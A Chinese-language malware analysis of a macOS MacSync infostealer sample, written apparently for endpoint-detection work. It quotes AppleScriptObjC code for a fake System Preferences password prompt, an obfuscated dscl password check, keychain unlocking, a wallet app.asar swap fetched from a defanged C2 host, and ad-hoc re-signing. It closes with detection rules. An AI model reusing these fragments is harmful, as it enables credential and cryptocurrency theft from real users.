---
sha256: 93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd
family: "MacSync"
package: "stage3_93f095b96d96.applescript"
app_name: "System Preferences / System Settings (spoofed)"
track: 密码框诱导
source: MalwareBazaar
first_seen: "2026-11-21 05:24:41"
analyzed_at: 2026-12-06
analysis_depth: deep_manual
ui_self_check: "受害者在 macOS 端执行 MacSync 三阶段载荷后，先被 AppleScriptObjC 渲染的置顶原生 AppKit 假「System Preferences」密码弹窗无限循环校验并窃取开机密码，再被「Terminal needs Full Disk Access」引导窗配合系统设置深链诱导授予完全磁盘访问权，同时本地 Ledger/Trezor 桌面钱包的 app.asar 被热替换重签以窃取助记词。"
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\93f095b96d962f0a\\93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.applescript"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.zip"
sample_on_disk: true
---

# [深度样本剖析] MacSync 2026-11 三阶段全链路源码深剖（`93f095b96d96` · AppleScriptObjC 原生 `NSAlert` × TCC 全盘深链 × Ledger/Trezor `app.asar` 本地篡改四合一）

> **本地落盘样本路径（已持久化到本机磁盘，可供后续深度逆向复查）**：
> - 样本文件：[93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.applescript](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/93f095b96d962f0a/93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.applescript) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\93f095b96d962f0a\93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.applescript`)
> - 加密归档包：[93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.zip) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd.zip`，密码 `infected`)

> **§4.4 界面诱骗一句话自检**：受害者在 macOS 端经 ClickFix 终端粘贴或假 DMG 运行 `MacSync` 2026-11 最新三阶段脚本（`106 KB` 源码实测）后，遭遇四重连环端侧界面诱骗：① 弃用传统 `display dialog` 改用 **AppleScriptObjC 原生 `NSAlert + NSSecureTextField`** 加载系统设置图标与浮窗置顶循环逼取开机密码；② 弹出 **`Full Disk Access` 专属引导窗**并深链直跳系统隐私设置诱开全盘访问；③ 解锁钥匙串与浏览器加密存储；④ 本地热替换 `Ledger Live / Ledger Wallet / Trezor Suite` 的 Electron `app.asar` 并用 `codesign -f -s -` 重签，在受害者下次打开硬件钱包客户端时直接弹出假助记词恢复框盗币。

## 一、基础身份与架构跃迁（对比 2026 初代 `593c2d77` vs. 2026-11 新版 `93f095b9`）

| 演化维度 | 2026 初代实测样本（`593c2d77f1bf`） | **2026-11-21 最新实测样本（`93f095b96d96`）** |
| :--- | :--- | :--- |
| **SHA-256** | `593c2d77f1bf98f5beff03fc094b950e4e4d1c8a306397a7db1f18bda9b5c695` | `93f095b96d962f0ace7fe7327f849a9a9d8d401ba63ff3df79b5e4a0c238a7cd` |
| **文件体积 / 载体** | `42,537` B 纯 AppleScript | **`106,016` B AppleScriptObjC**（显式声明 `use framework "Foundation"` + `use framework "AppKit"`） |
| **假密码框实现** | 传统 `display dialog ... with hidden answer` + `LockedIcon.icns` | **彻底弃用 `display dialog`**，改调原生 **`NSAlert` + `NSSecureTextField` + `NSApplicationActivationPolicyAccessory` + `NSFloatingWindowLevel`**，直接绕过基于 `display dialog` 特征的 EDR/检测规则！ |
| **字符串与命令混淆** | 明文标题与明文 `dscl . authonly` | **ASCII 码数组还原标题与文案（`fromCodes({...})`）** + **5 变量拼接 `dscl`**（`a="d", b="scl", c=" . ", d="auth", e="only "`） |
| **TCC 全盘访问诱导** | 无显式 FDA 引导窗 | **新增 `askPlaque` 独立子脚本引导窗** + 同步拉起 macOS Sequoia 与旧版双版本 `Privacy_AllFiles` 深链！ |

## 二、逐行源码还原：四大端侧界面诱导与提权模块

### 2.1 模块一：原生 AppKit 假系统设置密码框 + 隐身 Dock + 顶置循环校验（`askPass` + `getpwd` + `checkvalid`）
直接提取自 `93f095b9` 源码的核心片段：
```applescript
on askPass(ttl, msg)
    set NSApp to current application's NSApplication's sharedApplication()
    NSApp's setActivationPolicy:(current application's NSApplicationActivationPolicyAccessory)
    NSApp's activateIgnoringOtherApps:true
    set alert to current application's NSAlert's alloc()'s init()
    alert's setMessageText:ttl
    alert's setInformativeText:msg
    alert's addButtonWithTitle:"Continue" -- 仅设单按钮，彻底剥离 Cancel 取消出口！
    set ws to current application's NSWorkspace's sharedWorkspace()
    repeat with p in {"/System/Applications/System Settings.app", "/Applications/System Settings.app",
                      "/System/Applications/System Preferences.app", "/Applications/System Preferences.app"}
        set icn to ws's iconForFile:(p as text) -- 直接窃取官方系统设置图标！
    end repeat
    -- 兜底加载系统 SF Symbol "gearshape"
    set box to current application's NSSecureTextField's alloc()'s initWithFrame:(...)
```
- **ASCII 码解码还原的逐字原话（`getpwd` `repeat` 死循环内）**：
  - `ttl = fromCodes({83,121,115,116,101,109,32,80,114,101,102,101,114,101,110,99,101,115})` → **`"System Preferences"`**
  - `msg = fromCodes({89,111,117,32,115,104,111,117,108,100,...})` → **`"You should update the settings to launch the application."`**
- **反静态拼接的本机口令真伪校验器（`checkvalid`）**：
  ```applescript
  set a to "d"; set b to "scl"; set c to " . "; set d to "auth"; set e to "only "
  set r to do shell script (a & b & c & d & e) & quoted form of username & space & quoted form of password_entered
  ```
  校验失败则立即重新进入 `repeat` 无限重弹，直至拿到真实开机密码后立即调用 `security unlock-keychain -p <pwd>`、嵌入 Ruby 脚本打开 Keychain ACL（`openGenericPasswordAcl`）并全量拷贝 `~/Library/Keychains/*.keychain-db` 与 Chrome/Notes 密码。

### 2.2 模块二：TCC 完全磁盘访问（FDA）独立悬浮引导窗 + 双系统版本深链（`askPlaque`）
源码中内置 Base64 编码的独立子脚本，落地至 `/tmp/.fdaask-$$.as` 并设定 `1200` 秒超长超时与 **`NSFloatingWindowLevel`** 置顶悬浮，展示逐字原话：
> **标题**：`"Full Disk Access"`
> **正文**：`"Terminal needs Full Disk Access. Click Continue to open Settings. Turn on Terminal in the list. If Terminal is not there, click + and add it."`
> **图标**：直接借用 `/System/Applications/System Settings.app`

点击 `Continue` 后，立即连发两条跨 macOS 版本系统设置深链，强行将用户送往完全磁盘访问开关页：
- macOS Sequoia 15+：`open "x-apple.systempreferences:com.apple.settings.PrivacySecurity.extension?Privacy_AllFiles"`
- 旧版 macOS：`open "x-apple.preference.security?Privacy_AllFiles"`

### 2.3 模块三：Electron 桌面硬件钱包 `app.asar` 本地篡改与自签重封（持久化密码框投毒）
样本扫描 `/Applications/` 是否安装 **`Ledger Live.app`**、**`Ledger Wallet.app`** 与 **`Trezor Suite.app`**；一旦命中，从 C2（`http://judism[.]com/ledger/<buildtxd>`）拉取恶意 `app.asar` 与 `Info.plist`，直接覆盖原版 `/Applications/Ledger Live.app/Contents/Resources/app.asar` 并执行：
```bash
codesign -f -s - "/Applications/Ledger Live.app"
```
由此将正版桌面加密钱包永久改造成**本地高仿助记词/密码框陷阱**，下一次用户正常启动钱包时即在“真应用”界面内落入助记词收割陷阱。

## 三、面向端侧检测智能体（SG / HSDR / page-tagger / 3B Agent）的落地判据与鸿蒙 PC 迁移防线

1. **打破“只监控 `display dialog`”的旧假设**：`osascript` 现已全面升级为 `use framework "AppKit"` 直接创建原生 `NSAlert + NSSecureTextField + NSFloatingWindowLevel`；端侧必须基于**窗口宿主管控不变量**拦截——**只要 `window_owner` 非系统认证进程（macOS `SecurityAgent` / 鸿蒙 `UserIAM`），却加载系统设置图标/自称 `System Preferences`、无取消按钮且含密码输入框，即一档高置信拦截**。
2. **拦截 TCC 深链前置引导窗**：当非系统终端/临时脚本（`/tmp/.fdaask-*.as`）弹出置顶窗口指导用户点击 `Continue` 并紧跟唤起 `Privacy_AllFiles`（鸿蒙 PC 对应 `ohos.permission.ACCESS_USER_FULL_DISK` 手动设置深链）时，HSDR 立即阻断并提示风险。
3. **Electron 应用完整性防线**：监控非官方更新器进程对 `/Applications/*.app/Contents/Resources/app.asar` 的覆写及随后的 `codesign -f -s -`（ad-hoc 自签降级），阻断桌面钱包本地界面投毒。
